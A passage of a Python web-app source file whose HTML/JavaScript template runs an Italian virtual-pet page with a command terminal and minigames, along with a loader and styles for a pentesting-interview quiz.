  pet.fullness=Math.min(100,Math.max(0,pet.fullness||0));
  return pet;
}}
function savePet(pet){{
  pet.updated=Date.now()/1000;
  localStorage.setItem('sl_pet',JSON.stringify(pet));
  fetch('/api/pet',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(pet)}}).catch(function(){{}});
}}
function syncFromServer(){{
  fetch('/api/pet').then(function(r){{return r.json();}}).then(function(srv){{
    var u=parseFloat(srv.updated)||0;
    var lu=parseFloat(pet.updated)||0;
    if(u>lu){{
      var el=u>0?Math.max(0,Date.now()/1000-u):0;
      var tk=Math.floor(el/600);
      if(tk>0){{srv.happiness=Math.max(0,(srv.happiness||50)-tk);srv.fullness=Math.max(0,(srv.fullness||50)-tk);}}
      srv.happiness=Math.min(100,Math.max(0,srv.happiness||0));
      srv.fullness=Math.min(100,Math.max(0,srv.fullness||0));
      pet=srv;localStorage.setItem('sl_pet',JSON.stringify(pet));updateUI();
    }}
  }}).catch(function(){{}});
}}
function addStat(pet,key,d){{pet[key]=Math.min(100,Math.max(0,(pet[key]||0)+d));}}
function getMood(h){{if(h>=80)return'Estasiato';if(h>=60)return'Contento';if(h>=40)return'Ok';if(h>0)return'Triste';return SAD_LINE;}}
function barColor(v){{return v>=60?'var(--green,#2ecc71)':v>=30?'var(--yellow,#f39c12)':'var(--red,#e74c3c)';}}

var pet=loadPet();
savePet(pet);
syncFromServer();

var artEl=document.getElementById('pet-art');
var scene=document.getElementById('seal-scene');
var out=document.getElementById('term-output');
var input=document.getElementById('term-input');
var box=document.getElementById('suggestions');

function updateUI(){{
  var h=pet.happiness,f=pet.fullness;
  document.getElementById('bar-happy').style.width=h+'%';
  document.getElementById('bar-happy').style.background=barColor(h);
  document.getElementById('bar-full').style.width=f+'%';
  document.getElementById('bar-full').style.background=barColor(f);
  document.getElementById('val-happy').textContent=h+'%';
  document.getElementById('val-full').textContent=f+'%';
  document.getElementById('pet-mood').innerHTML='Umore: <strong>'+getMood(h)+'</strong>';
}}

var nameEl=document.getElementById('pet-name-display');
nameEl.textContent=pet.name||'SeaLion';
nameEl.onclick=function(){{
  var inp=document.createElement('input');
  inp.className='pet-name-input';
  inp.value=pet.name;
  inp.maxLength=24;
  nameEl.replaceWith(inp);
  inp.focus();inp.select();
  function done(){{
    var v=inp.value.trim()||'SeaLion';
    pet.name=v.substring(0,24);savePet(pet);
    var n=document.createElement('div');
    n.className='pet-sidebar-name';n.id='pet-name-display';
    n.textContent=pet.name;n.onclick=nameEl.onclick;
    inp.replaceWith(n);nameEl=n;
    setBubble(pet.name+' ha un nuovo nome!');
  }}
  inp.onblur=done;
  inp.onkeydown=function(e){{if(e.key==='Enter')done();}};
}};

/* --- WAG (homepage style: mousedown/up) --- */
var wagFrames={wag_frames_js};
var wagSeq=[2,3,4,3,2,1,0,1];
var origArt=artEl.textContent;
var wagTid=null,wagFi=0;
function wagStep(){{artEl.textContent=wagFrames[wagSeq[wagFi%wagSeq.length]];wagFi++;}}
function wagStart(e){{e.preventDefault();if(wagTid||barking)return;wagFi=0;wagStep();wagTid=setInterval(wagStep,200);}}
function wagStop(noBark){{if(wagTid){{clearInterval(wagTid);wagTid=null;}}if(noBark!==true){{doBark();}}else{{artEl.textContent=origArt;}}}}
artEl.addEventListener('mousedown',wagStart);
artEl.addEventListener('mouseup',wagStop);
artEl.addEventListener('mouseleave',function(){{if(wagTid){{clearInterval(wagTid);wagTid=null;}}artEl.textContent=origArt;}});
artEl.addEventListener('touchstart',wagStart,{{passive:false}});
artEl.addEventListener('touchend',wagStop);
artEl.style.cursor='pointer';

/* --- BARK after activity --- */
var barkFrame1={bark1_js};
var barkFrame2={bark2_js};
var barking=false;
function doBark(){{
  barking=true;
  artEl.textContent=origArt;
  var seq=[barkFrame1,barkFrame2,barkFrame1,barkFrame2,barkFrame1,barkFrame2,barkFrame1,barkFrame2];
  var i=0;
  var tid=setInterval(function(){{
    if(i<seq.length){{artEl.textContent=seq[i];i++;}}
    else{{clearInterval(tid);artEl.textContent=origArt;barking=false;}}
  }},200);
}}

function setBubble(msg){{document.getElementById('pet-bubble').textContent=msg;}}

function floatMsg(text,color){{
  var el=document.createElement('div');
  el.className='pet-float-msg';
  el.style.color=color||'var(--green,#2ecc71)';
  el.textContent=text;
  el.style.left=Math.floor(Math.random()*40+20)+'%';
  el.style.top='10%';
  scene.appendChild(el);
  setTimeout(function(){{el.remove();}},1900);
}}

function spawnFish(fish){{
  var el=document.createElement('pre');
  el.className='pet-fish-swim';
  el.textContent=fish.art.join('\\n');
  el.style.bottom='20%';
  scene.appendChild(el);
  setTimeout(function(){{el.remove();}},2300);
}}

updateUI();

/* --- TERMINAL --- */
var cmds=['feed','play','games','minigame','annoy','help','stats','clear','blackjack','wordle','guess','8ball'];
var hist=[],hpos=-1;
var sel=-1;
var activeGame=null;

function showSuggestions(val){{
  if(!val){{box.innerHTML='';box.classList.remove('open');sel=-1;return;}}
  var m=cmds.filter(function(c){{return c.indexOf(val)===0&&c!==val;}});
  if(val.indexOf('name ')===0)m=[];
  if(!m.length){{box.innerHTML='';box.classList.remove('open');sel=-1;return;}}
  box.innerHTML=m.map(function(c,i){{return'<div class="sg'+(i===sel?' sel':'')+'" data-i="'+i+'">'+c+'</div>';}}).join('');
  box.classList.add('open');
  box.querySelectorAll('.sg').forEach(function(s){{s.onclick=function(){{input.value=s.textContent;box.innerHTML='';box.classList.remove('open');sel=-1;input.focus();}}}});
}}

input.addEventListener('input',function(){{sel=-1;showSuggestions(input.value.trim().toLowerCase());}});
input.addEventListener('keydown',function(e){{
  var items=box.querySelectorAll('.sg');
  if(e.key==='ArrowDown'&&items.length){{e.preventDefault();sel=Math.min(sel+1,items.length-1);showSuggestions(input.value.trim().toLowerCase());return;}}
  if(e.key==='ArrowUp'){{
    if(items.length&&sel>0){{e.preventDefault();sel--;showSuggestions(input.value.trim().toLowerCase());return;}}
    if(!items.length||sel<=0){{e.preventDefault();if(hpos<0)hpos=hist.length;if(hpos>0){{hpos--;input.value=hist[hpos];}}return;}}
  }}
  if(e.key==='ArrowDown'&&!items.length){{e.preventDefault();if(hpos>=0&&hpos<hist.length-1){{hpos++;input.value=hist[hpos];}}else{{hpos=-1;input.value='';}}return;}}
  if(e.key==='Enter'){{
    e.preventDefault();
    var suggestion=!activeGame&&box.classList.contains('open')&&items.length?items[Math.max(sel,0)]:null;
    var raw=suggestion?suggestion.textContent.trim():input.value.trim();
    if(!raw)return;
    input.value='';box.innerHTML='';box.classList.remove('open');sel=-1;
    hist.push(raw);hpos=-1;
    runCmd(raw.toLowerCase(),raw);
  }}
  if(e.key==='Escape'){{box.innerHTML='';box.classList.remove('open');sel=-1;}}
}});

document.addEventListener('click',function(e){{if(!e.target.closest('.terminal-input')){{box.classList.remove('open');}}}});

function termOut(html){{out.innerHTML=html;}}

function runCmd(cmd,raw){{
  if(activeGame){{
    activeGame.handle(cmd,raw);
    return;
  }}
  if(cmd==='clear'){{out.innerHTML='';return;}}
  if(cmd==='help'){{
    termOut(
      '<span class="t-head">SeaLion Pet — Comandi</span>\\n\\n'+
      '  <span class="t-accent">feed</span>       <span class="t-line">Pesca un pesce e nutri il sealion</span>\\n'+
      '  <span class="t-accent">play</span>       <span class="t-line">Gioca col sealion (+12 felicità, -6 sazietà)</span>\\n'+
      '  <span class="t-accent">annoy</span>      <span class="t-line">Infastidisci il sealion (-5 felicità)</span>\\n'+
      '  <span class="t-accent">games</span>      <span class="t-line">Minigiochi: blackjack, wordle, guess, 8ball</span>\\n'+
      '  <span class="t-accent">minigame</span>   <span class="t-line">Quiz fullscreen per colloquio pentesting</span>\\n'+
      '  <span class="t-accent">stats</span>      <span class="t-line">Mostra le statistiche del pet</span>\\n'+
      '  <span class="t-accent">name</span> <span class="t-line">&lt;nome&gt;</span>  <span class="t-line">Rinomina il pet</span>\\n'+
      '  <span class="t-accent">clear</span>      <span class="t-line">Pulisci il terminale</span>\\n'
    );
    return;
  }}
  if(cmd==='stats'){{
    termOut(
      '<span class="t-head">'+pet.name+' — Statistiche</span>\\n\\n'+
      '  <span class="t-accent">Felicità</span>  <span class="t-line">'+pet.happiness+'%</span>\\n'+
      '  <span class="t-accent">Sazietà</span>   <span class="t-line">'+pet.fullness+'%</span>\\n'+
      '  <span class="t-accent">Umore</span>     <span class="t-line">'+getMood(pet.happiness)+'</span>\\n'
    );
    return;
  }}
  if(cmd.indexOf('name ')===0){{
    var nn=raw.substring(5).trim().substring(0,24)||'SeaLion';
    pet.name=nn;savePet(pet);
    nameEl.textContent=pet.name;
    setBubble(pet.name+' ha un nuovo nome!');
    termOut('<span class="t-grn">&#10003;</span> <span class="t-line">Rinominato in <span class="t-accent">'+pet.name+'</span></span>');
    return;
  }}
  if(cmd==='feed'){{doFeed();return;}}
  if(cmd==='play'){{doPlay();return;}}
  if(cmd==='annoy'){{doAnnoy();return;}}
  if(cmd==='games'){{showGames();return;}}
  if(cmd==='minigame'){{var bm=document.querySelector('meta[name="base-path"]');location.href=(bm?bm.content:'/')+'pet/minigame';return;}}
  if(cmd==='blackjack'){{initBlackjack();return;}}
  if(cmd==='wordle'){{initWordle();return;}}
  if(cmd==='guess'){{initGuess();return;}}
  if(cmd==='8ball'){{init8Ball();return;}}
  if(cmd==='back'){{
    activeGame=null;
    showGames();
    return;
  }}
  termOut('<span class="t-line">Comando sconosciuto: <span class="t-accent">'+cmd+'</span> — scrivi <span class="t-accent">help</span> per la lista</span>');
}}

/* sidebar buttons */
document.querySelectorAll('.pet-action-btn').forEach(function(btn){{
  btn.addEventListener('click',function(){{
    runCmd(btn.dataset.cmd,btn.dataset.cmd);
    input.focus();
  }});
}});

/* --- FEED --- */
function doFeed(){{
  var fish=FISH[Math.floor(Math.random()*FISH.length)];
  spawnFish(fish);
  addStat(pet,'fullness',fish.value);
  addStat(pet,'happiness',5);
  pet.last_fed=new Date().toISOString().split('T')[0];
  savePet(pet);updateUI();
  setBubble('AAAAAA!');
  floatMsg('+'+fish.value+'% sazietà','var(--green,#2ecc71)');
  setTimeout(function(){{floatMsg('+5% felicità','var(--yellow,#f39c12)');}},400);
  termOut('<span class="t-grn">&#10003;</span> <span class="t-accent">'+fish.name+'</span> <span class="t-line">— +'+fish.value+'% sazietà, +5% felicità</span>');
  doBark();
}}

/* --- PLAY --- */
function doPlay(){{
  addStat(pet,'happiness',12);
  addStat(pet,'fullness',-6);
  savePet(pet);updateUI();
  if(wagTid){{clearInterval(wagTid);wagTid=null;}}
  wagFi=0;wagStep();wagTid=setInterval(wagStep,200);
  setTimeout(function(){{wagStop(true);}},1600);
  var reaction=pet.happiness===0?SAD_LINE:HAPPY_LINES[Math.floor(Math.random()*HAPPY_LINES.length)];
  setBubble(reaction);
  floatMsg('+12% felicità','var(--yellow,#f39c12)');
  setTimeout(function(){{floatMsg('-6% sazietà','var(--red,#e74c3c)');}},400);
  termOut('<span class="t-grn">&#10003;</span> <span class="t-line">Giocato con '+pet.name+' (+12 felicità, -6 sazietà)</span>');
  doBark();
}}

/* --- ANNOY --- */
function doAnnoy(){{
  addStat(pet,'happiness',-5);savePet(pet);updateUI();
  var phrase=ANNOY_LINES[Math.floor(Math.random()*ANNOY_LINES.length)].replace('{{name}}',pet.name);
  setBubble(phrase);
  scene.classList.add('shake-anim');
  setTimeout(function(){{scene.classList.remove('shake-anim');}},500);
  floatMsg('-5% felicità','var(--red,#e74c3c)');
  termOut('<span style="color:var(--red,#e74c3c)">&#10007;</span> <span class="t-line">'+phrase+'</span>');
  doBark();
}}

/* --- GAMES --- */
function gameReward(won){{
  var d=won===true?18:won==='draw'?8:4;
  addStat(pet,'happiness',d);savePet(pet);updateUI();
  setBubble(pet.happiness===0?SAD_LINE:HAPPY_LINES[Math.floor(Math.random()*HAPPY_LINES.length)]);
  var note=won===true?'Vittoria! +18 felicità':won==='draw'?'Pareggio +8 felicità':'Perso, +4 felicità';
  floatMsg('+'+(won===true?18:won==='draw'?8:4)+' felicità','var(--yellow,#f39c12)');
  doBark();
  return note;
}}

function showGames(){{
  activeGame=null;
  termOut(
    '<span class="t-head">Minigiochi</span>\\n\\n'+
    '  <span class="t-accent">blackjack</span>  <span class="t-line">Hit o Stand contro il sealion</span>\\n'+
    '  <span class="t-accent">wordle</span>     <span class="t-line">Indovina la parola in 6 tentativi</span>\\n'+
    '  <span class="t-accent">guess</span>      <span class="t-line">Numero 1-100 in 7 tentativi</span>\\n'+
    '  <span class="t-accent">8ball</span>      <span class="t-line">Chiedi al sealion del futuro</span>\\n\\n'+
    '  <span class="t-accent">minigame</span>   <span class="t-line">500 domande per il colloquio pentesting</span>\\n\\n'+
    '<span class="t-line">Digita il nome del gioco per iniziare. <span class="t-accent">back</span> per tornare.</span>'
  );
}}

/* -- BLACKJACK -- */
function initBlackjack(){{
  var suits=['\\u2660','\\u2665','\\u2666','\\u2663'];
  var ranks=['A','2','3','4','5','6','7','8','9','10','J','Q','K'];
  var deck=[];
  for(var s=0;s<suits.length;s++)for(var r=0;r<ranks.length;r++)deck.push({{rank:ranks[r],suit:suits[s],red:s===1||s===2}});
  for(var i=deck.length-1;i>0;i--){{var j=Math.floor(Math.random()*(i+1));var t=deck[i];deck[i]=deck[j];deck[j]=t;}}
  var di=0;
  function draw(){{return deck[di++];}}
  function cardVal(c){{if('JQK'.indexOf(c.rank)>=0)return 10;if(c.rank==='A')return 11;return parseInt(c.rank);}}
  function handTotal(h){{var t=0,a=0;for(var i=0;i<h.length;i++){{t+=cardVal(h[i]);if(h[i].rank==='A')a++;}}while(t>21&&a){{t-=10;a--;}}return t;}}
  function renderCard(c,hidden){{
    if(hidden)return'<div class="bj-card hidden">?</div>';
    return'<div class="bj-card'+(c.red?' red':'')+'">'+c.rank+'<span style="font-size:10px;position:absolute;bottom:2px;right:3px">'+c.suit+'</span></div>';
  }}
  var player=[draw(),draw()],dealer=[draw(),draw()];
  var over=false;

  function render(showD){{
    var h='<span class="t-head">Blackjack</span>\\n\\n';
    h+='<span class="t-line">Dealer:</span> ';
    h+='<div class="bj-cards">';
    for(var i=0;i<dealer.length;i++)h+=renderCard(dealer[i],!showD&&i===1);
    h+='</div>';
    if(showD)h+='<span class="t-line">Totale: '+handTotal(dealer)+'</span>\\n';
    h+='<span class="t-line">Tu:</span> ';
    h+='<div class="bj-cards">';
    for(var i=0;i<player.length;i++)h+=renderCard(player[i],false);
    h+='</div>';
    h+='<span class="t-line">Totale: '+handTotal(player)+'</span>\\n';
    if(!over)h+='\\n<span class="t-line">Digita <span class="t-accent">hit</span> o <span class="t-accent">stand</span></span>';
    out.innerHTML=h;
  }}

  function finish(){{
    over=true;
    while(handTotal(dealer)<17)dealer.push(draw());
    render(true);
    var pt=handTotal(player),dt=handTotal(dealer);
    var msg='',won;
    if(pt>21){{msg='<span style="color:var(--red,#e74c3c)">Sballato! Hai perso.</span>';won=false;}}
    else if(dt>21){{msg='<span style="color:var(--green,#2ecc71)">Dealer sballato! Hai vinto!</span>';won=true;}}
    else if(pt>dt){{msg='<span style="color:var(--green,#2ecc71)">Hai vinto!</span>';won=true;}}
    else if(pt===dt){{msg='<span style="color:var(--yellow,#f39c12)">Pareggio!</span>';won='draw';}}
    else{{msg='<span style="color:var(--red,#e74c3c)">Ha vinto il dealer!</span>';won=false;}}
    var note=gameReward(won);
    out.innerHTML+='\\n'+msg+'\\n<span class="t-line">'+note+'</span>\\n\\n<span class="t-line">Digita <span class="t-accent">back</span> per tornare ai giochi</span>';
    activeGame=null;
  }}

  render(false);
  if(handTotal(player)===21){{finish();return;}}

  activeGame={{
    handle:function(cmd){{
      if(cmd==='hit'){{player.push(draw());if(handTotal(player)>=21)finish();else render(false);}}
      else if(cmd==='stand'){{finish();}}
      else if(cmd==='back'){{activeGame=null;showGames();}}
    }}
  }};
}}

/* -- WORDLE -- */
function initWordle(){{
  var word=WORDLE_WORDS[Math.floor(Math.random()*WORDLE_WORDS.length)].toLowerCase();
  var wlen=word.length,maxTries=6,row=0,col=0;
  var grid=[];for(var i=0;i<maxTries;i++)grid.push(new Array(wlen).fill(''));
  var keyStates={{}};
  var gameOver=false;

  function render(){{
    var h='<span class="t-head">Wordle</span> <span class="t-line">— indovina la parola di '+wlen+' lettere</span>\\n\\n';
    h+='<div class="wordle-grid">';
    for(var r=0;r<maxTries;r++){{
      h+='<div class="wordle-row" id="wr-'+r+'">';
      for(var c=0;c<wlen;c++){{
        var ch=grid[r][c]||'';
        var cls='wordle-cell';if(ch)cls+=' filled';
        h+='<div class="'+cls+'" id="wc-'+r+'-'+c+'">'+ch.toUpperCase()+'</div>';
      }}
      h+='</div>';
    }}
    h+='</div>';
    h+='<div class="wordle-kb">';
    var rows=['qwertyuiop','asdfghjkl','zxcvbnm'];
    for(var kr=0;kr<rows.length;kr++){{
      h+='<div class="wordle-kb-row">';
      if(kr===2)h+='<button class="wordle-key wide" data-key="Enter">Invio</button>';
      for(var ki=0;ki<rows[kr].length;ki++){{
        var k=rows[kr][ki];var kc='wordle-key';
        if(keyStates[k])kc+=' '+keyStates[k];
        h+='<button class="'+kc+'" data-key="'+k+'">'+k+'</button>';
      }}
      if(kr===2)h+='<button class="wordle-key wide" data-key="Backspace">&larr;</button>';
      h+='</div>';
    }}
    h+='</div>';
    h+='<div id="wd-msg" style="text-align:center;font-size:13px;min-height:18px;margin-top:6px"></div>';
    out.innerHTML=h;
    out.querySelectorAll('.wordle-key').forEach(function(b){{b.addEventListener('click',function(){{handleKey(b.dataset.key);}});}});
  }}

  function handleKey(k){{
    if(gameOver)return;
    if(k==='Backspace'){{if(col>0){{col--;grid[row][col]='';render();}}return;}}
    if(k==='Enter'){{if(col<wlen)return;checkRow();return;}}
    if(k.length===1&&k>='a'&&k<='z'&&col<wlen){{grid[row][col]=k;col++;render();}}
  }}

  function checkRow(){{
    var guess=grid[row].join('');
    var remaining=word.split('');
    var colors=new Array(wlen).fill('absent');
    for(var i=0;i<wlen;i++){{if(guess[i]===word[i]){{colors[i]='correct';remaining[i]=null;}}}}
    for(var i=0;i<wlen;i++){{if(colors[i]==='correct')continue;var idx=remaining.indexOf(guess[i]);if(idx>=0){{colors[i]='present';remaining[idx]=null;}}}}
    for(var i=0;i<wlen;i++){{
      var cell=document.getElementById('wc-'+row+'-'+i);
      cell.className='wordle-cell '+colors[i];
      var k=guess[i];
      if(!keyStates[k]||colors[i]==='correct'||(colors[i]==='present'&&keyStates[k]==='absent'))keyStates[k]=colors[i];
    }}
    render();
    for(var i=0;i<wlen;i++)document.getElementById('wc-'+row+'-'+i).className='wordle-cell '+colors[i];
    if(guess===word){{
      gameOver=true;
      document.getElementById('wd-msg').innerHTML='<span style="color:var(--green,#2ecc71)">Bravo! Indovinata in '+(row+1)+' tentativi!</span>';
      var note=gameReward(true);
      activeGame=null;
      setTimeout(function(){{
        out.innerHTML+='\\n<span class="t-line">'+note+'</span>\\n<span class="t-line">Digita <span class="t-accent">back</span> per tornare ai giochi</span>';
      }},500);
      return;
    }}
    row++;col=0;
    if(row>=maxTries){{
      gameOver=true;
      document.getElementById('wd-msg').innerHTML='<span style="color:var(--red,#e74c3c)">La parola era: <strong>'+word.toUpperCase()+'</strong></span>';
      var note=gameReward(false);
      activeGame=null;
      setTimeout(function(){{
        out.innerHTML+='\\n<span class="t-line">'+note+'</span>\\n<span class="t-line">Digita <span class="t-accent">back</span> per tornare ai giochi</span>';
      }},500);
    }}
  }}

  document.addEventListener('keydown',function wdKey(e){{
    if(activeGame!==wdGame){{document.removeEventListener('keydown',wdKey);return;}}
    if(e.key==='Backspace'||e.key==='Enter'){{handleKey(e.key);e.preventDefault();}}
    else if(e.key.length===1&&e.key>='a'&&e.key<='z')handleKey(e.key);
    else if(e.key.length===1&&e.key>='A'&&e.key<='Z')handleKey(e.key.toLowerCase());
  }});

  render();
  var wdGame={{
    handle:function(cmd){{
      if(cmd==='back'){{activeGame=null;showGames();}}
    }}
  }};
  activeGame=wdGame;
}}

/* -- GUESS -- */
function initGuess(){{
  var secret=Math.floor(Math.random()*100)+1;
  var maxTries=7,attempt=0,history=[];
  var guessOver=false;

  function render(){{
    var h='<span class="t-head">Indovina il numero</span> <span class="t-line">— da 1 a 100, '+maxTries+' tentativi</span>\\n\\n';
    if(history.length){{
      for(var i=0;i<history.length;i++){{
        var e=history[i];
        var col=e.dir==='correct'?'var(--green,#2ecc71)':e.dir==='low'?'var(--red,#e74c3c)':'var(--yellow,#f39c12)';
        var hint=e.dir==='correct'?'Esatto!':e.dir==='low'?'Troppo basso':'Troppo alto';
        h+='  <span style="color:'+col+'">'+e.val+' — '+hint+'</span>\\n';
      }}
      h+='\\n';
    }}
    if(!guessOver)h+='<span class="t-line">Tentativo '+(attempt+1)+'/'+maxTries+' — digita un numero</span>';
    out.innerHTML=h;
  }}

  render();
  activeGame={{
    handle:function(cmd){{
      if(cmd==='back'){{activeGame=null;showGames();return;}}
      var v=parseInt(cmd);
      if(isNaN(v)||v<1||v>100)return;
      attempt++;
      if(v===secret){{
        guessOver=true;
        history.push({{val:v,dir:'correct'}});
        render();
        var note=gameReward(true);
        out.innerHTML+='\\n<span class="t-line">'+note+'</span>\\n<span class="t-line">Digita <span class="t-accent">back</span> per tornare</span>';
        activeGame=null;return;
      }}
      history.push({{val:v,dir:v<secret?'low':'high'}});
      if(attempt>=maxTries){{
        guessOver=true;
        history.push({{val:secret,dir:'correct'}});
        render();
        var note=gameReward(false);
        out.innerHTML+='\\n<span style="color:var(--red,#e74c3c)">Era '+secret+'!</span>\\n<span class="t-line">'+note+'</span>\\n<span class="t-line">Digita <span class="t-accent">back</span> per tornare</span>';
        activeGame=null;return;
      }}
      render();
    }}
  }};
}}

/* -- 8BALL -- */
function init8Ball(){{
  termOut(
    '<span class="t-head">8Ball</span> <span class="t-line">— fai una domanda al sealion</span>\\n\\n'+
    '<div class="ball-circle" id="bl-circle"><div class="ball-inner">8</div></div>\\n'+
    '<span class="t-line">Digita la tua domanda...</span>'
  );
  activeGame={{
    handle:function(cmd){{
      if(cmd==='back'){{activeGame=null;showGames();return;}}
      var circle=document.getElementById('bl-circle');
      if(circle)circle.classList.add('shaking');
      setTimeout(function(){{
        if(circle)circle.classList.remove('shaking');
        var ans=BALL_ANSWERS[Math.floor(Math.random()*BALL_ANSWERS.length)];
        var note=gameReward('draw');
        termOut(
          '<span class="t-head">8Ball</span>\\n\\n'+
          '<div class="ball-circle"><div class="ball-inner">8</div></div>\\n'+
          '<span class="t-accent" style="font-style:italic;display:block;text-align:center;margin:8px 0">'+ans+'</span>\\n\\n'+
          '<span class="t-line">'+note+'</span>\\n'+
          '<span class="t-line">Fai un\\\'altra domanda o digita <span class="t-accent">back</span></span>'
        );
      }},700);
    }}
  }};
}}

}})();
</script>
"""
    return _base_html("Pet Portal", body, active="pet")


def _load_pentest_questions() -> dict:
    """Carica e valida la banca del minigame senza rendere fragile SLWeb."""
    fallback = {
        "schema_version": 1,
        "default_question_count": 10,
        "questions": [],
        "load_error": "Banca domande non disponibile.",
    }
    try:
        data = json.loads(PENTEST_QUESTIONS_FILE.read_text(encoding="utf-8"))
        questions = data.get("questions") if isinstance(data, dict) else None
        if not isinstance(questions, list):
            raise ValueError("Il campo questions deve essere un array")
        seen: set[int] = set()
        valid: list[dict] = []
        for question in questions:
            if not isinstance(question, dict):
                continue
            qid = question.get("id")
            if not isinstance(qid, int) or qid in seen:
                continue
            required = ("category", "topic", "difficulty", "type", "question", "answer", "explanation")
            if any(not isinstance(question.get(key), str) or not question.get(key).strip() for key in required):
                continue
            if question["difficulty"] not in {"Base", "Intermedio", "Avanzato", "EXTREME"}:
                continue
            if question["type"] not in {"multiple_choice", "completion"}:
                continue
            if question["type"] == "multiple_choice":
                choices = question.get("choices")
                if not isinstance(choices, list) or len(choices) < 2:
                    continue
                if sum(bool(choice.get("correct")) for choice in choices if isinstance(choice, dict)) != 1:
                    continue
            elif "____" not in question["question"]:
                continue
            seen.add(qid)
            valid.append(question)
        data["questions"] = valid
        data["load_error"] = "" if valid else "La banca JSON non contiene domande valide."
        return data
    except Exception as exc:
        fallback["load_error"] = f"Impossibile caricare la banca domande: {exc}"
        return fallback


def _page_minigame() -> str:
    payload = json.dumps(_load_pentest_questions(), ensure_ascii=False).replace("</", "<\\/")
    body = f"""\
<style>
body{{overflow:hidden}}
.quiz-app{{height:calc(100vh - 45px);min-height:560px;background:var(--bg);display:grid;grid-template-rows:auto 1fr auto;position:relative}}
.quiz-top{{display:grid;grid-template-columns:1fr auto 1fr;align-items:center;gap:16px;padding:14px 22px;border-bottom:1px solid var(--border);background:var(--surface)}}
.quiz-left{{display:flex;align-items:center;gap:10px;min-width:0}}.quiz-title{{font-size:13px;font-weight:700;color:var(--accent);white-space:nowrap}}
.quiz-progress{{font-size:12px;color:var(--text2);text-align:center}}.quiz-score{{justify-self:end;font-size:12px;color:var(--text2);white-space:nowrap}}
.quiz-icon{{width:40px;height:40px;border:1px solid var(--border);background:var(--bg);color:var(--text);border-radius:8px;display:grid;place-items:center;cursor:pointer;font:700 20px/1 inherit}}
.quiz-icon:hover{{border-color:var(--accent);color:var(--accent);background:var(--hover)}}
.quiz-stage{{min-height:0;overflow-y:auto;padding:clamp(20px,5vh,58px) clamp(18px,7vw,96px);display:flex;justify-content:center}}
.quiz-card{{width:min(100%,980px);align-self:center}}.quiz-meta{{display:flex;gap:7px;flex-wrap:wrap;margin-bottom:18px}}
.quiz-chip{{font-size:11px;letter-spacing:.2px;border:1px solid var(--border);background:var(--surface);color:var(--text2);padding:5px 9px;border-radius:999px}}
.quiz-chip.id{{color:var(--green);border-color:rgba(63,185,80,.35)}}.quiz-chip.level{{color:var(--yellow)}}
.quiz-question{{font-size:clamp(22px,3vw,36px);line-height:1.32;font-weight:700;color:var(--text);margin:0 0 28px;letter-spacing:-.02em}}
.quiz-options{{display:grid;grid-template-columns:1fr 1fr;gap:12px}}.quiz-option{{text-align:left;border:1px solid var(--border);background:var(--surface);color:var(--text);border-radius:9px;padding:15px 17px;font:inherit;line-height:1.45;cursor:pointer;display:flex;gap:12px;transition:.15s}}
.quiz-option:hover:not(:disabled){{border-color:var(--accent);transform:translateY(-1px)}}.quiz-option .letter{{color:var(--accent);font-weight:800;flex:0 0 auto}}
.quiz-option.correct{{border-color:var(--green);background:rgba(63,185,80,.1)}}.quiz-option.wrong{{border-color:var(--red);background:rgba(248,81,73,.1)}}.quiz-option:disabled{{cursor:default;color:var(--text)}}
.quiz-question.completion{{white-space:pre-wrap}}
.quiz-inline-input{{display:inline-block;width:clamp(120px,30vw,340px);min-width:8ch;margin:0 .18em;padding:.12em .35em;border:0;border-bottom:2px solid var(--accent);background:var(--surface);color:var(--accent2);border-radius:4px 4px 0 0;font:inherit;font-weight:700;line-height:1.25;outline:none;vertical-align:baseline}}
.quiz-inline-input:focus{{background:var(--surface2);box-shadow:0 3px 0 rgba(63,185,80,.15)}}.quiz-inline-input:disabled{{color:var(--text2);border-color:var(--border)}}
.quiz-actions{{display:flex;gap:10px;flex-wrap:wrap;margin-top:14px}}
.quiz-btn{{border:1px solid var(--border);background:var(--surface);color:var(--text);border-radius:7px;padding:10px 15px;font:600 13px inherit;cursor:pointer}}
.quiz-btn:hover{{border-color:var(--accent);color:var(--accent)}}.quiz-btn.primary{{background:var(--accent);border-color:var(--accent);color:var(--bg)}}
.quiz-feedback{{margin-top:20px;border-left:3px solid var(--accent);background:var(--surface);padding:16px 18px;border-radius:0 8px 8px 0}}
.quiz-feedback.good{{border-color:var(--green)}}.quiz-feedback.bad{{border-color:var(--red)}}.quiz-feedback h3{{font-size:14px;margin:0 0 7px;color:var(--text)}}.quiz-feedback p{{font-size:13px;line-height:1.6;color:var(--text2);margin:6px 0}}.quiz-feedback strong{{color:var(--text)}}
.quiz-nav{{display:grid;grid-template-columns:1fr auto 1fr;align-items:center;padding:12px 22px;border-top:1px solid var(--border);background:var(--surface)}}
.quiz-arrow{{width:48px;height:44px;border:1px solid var(--border);border-radius:8px;background:var(--bg);color:var(--text);font-size:23px;cursor:pointer}}.quiz-arrow:hover:not(:disabled){{border-color:var(--accent);color:var(--accent)}}.quiz-arrow:disabled{{opacity:.3;cursor:default}}#quiz-next{{justify-self:end}}
.quiz-nav-status{{font-size:11px;color:var(--text2);text-align:center}}.quiz-dots{{display:flex;gap:4px;justify-content:center;margin-top:5px;max-width:50vw;flex-wrap:wrap}}.quiz-dot{{width:6px;height:6px;border-radius:50%;background:var(--border)}}.quiz-dot.current{{background:var(--accent)}}.quiz-dot.done{{background:var(--green)}}
.quiz-settings{{position:fixed;inset:45px auto 0 0;width:min(390px,100%);background:var(--surface);border-right:1px solid var(--border);z-index:120;transform:translateX(-102%);transition:transform .2s;box-shadow:12px 0 32px rgba(0,0,0,.35);display:flex;flex-direction:column}}.quiz-settings.open{{transform:translateX(0)}}
.quiz-settings-head{{display:flex;align-items:center;justify-content:space-between;padding:18px;border-bottom:1px solid var(--border)}}.quiz-settings-head h2{{font-size:17px;margin:0}}.quiz-settings-body{{padding:18px;overflow-y:auto;flex:1}}.quiz-field{{margin-bottom:21px}}.quiz-field>label,.quiz-label{{display:block;color:var(--text2);font-size:11px;text-transform:uppercase;letter-spacing:.7px;font-weight:700;margin-bottom:9px}}
.quiz-checks{{display:flex;flex-direction:column;gap:7px}}.quiz-check{{display:flex;align-items:flex-start;gap:9px;font-size:13px;color:var(--text);cursor:pointer}}.quiz-check input{{accent-color:var(--accent);margin-top:2px}}
.quiz-number{{width:100%;border:1px solid var(--border);background:var(--bg);color:var(--text);border-radius:7px;padding:10px 12px;font:inherit;outline:none}}.quiz-number:focus{{border-color:var(--accent)}}
